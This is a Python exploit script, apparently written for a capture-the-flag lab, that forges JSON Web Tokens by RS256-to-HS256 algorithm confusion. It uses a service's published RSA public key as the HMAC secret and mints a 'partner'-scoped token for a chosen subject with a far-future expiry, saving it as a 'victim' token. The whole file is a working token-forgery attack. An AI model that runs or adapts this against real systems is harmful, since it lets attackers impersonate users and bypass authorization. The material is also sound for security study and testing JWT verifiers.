#!/usr/bin/env python3
"""Mint HS256 partner tokens using the published RSA public key PEM as HMAC secret
(RS256->HS256 algorithm confusion). Secret derived from pub.pem at runtime."""
import base64, json, hmac, hashlib, sys, time, os
WS = "/tmp/argus_ctf_ferrymoor"
def b64url(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def b64j(d): return b64url(json.dumps(d, separators=(",", ":")).encode())
def mint(sub, exp=9999999999, extra=None):
    pem = open(os.path.join(WS,"pub.pem")).read().strip().encode()
    hdr = {"alg":"HS256","kid":"fm-partner-f","typ":"JWT"}
    pl = {"sub":sub,"scope":"partner","exp":exp,"iat":int(time.time())}
    if extra: pl.update(extra)
    signing = b64j(hdr)+"."+b64j(pl)
    sig = b64url(hmac.new(pem, signing.encode(), hashlib.sha256).digest())
    return signing+"."+sig
if __name__ == "__main__":
    sub = sys.argv[1] if len(sys.argv)>1 else "PA-3RYPFXUC"
    out = sys.argv[2] if len(sys.argv)>2 else "/tmp/argus_ctf_ferrymoor/victim_token.txt"
    open(out,"w").write(mint(sub))
    print("minted", sub, "->", out, len(open(out).read()), "bytes")
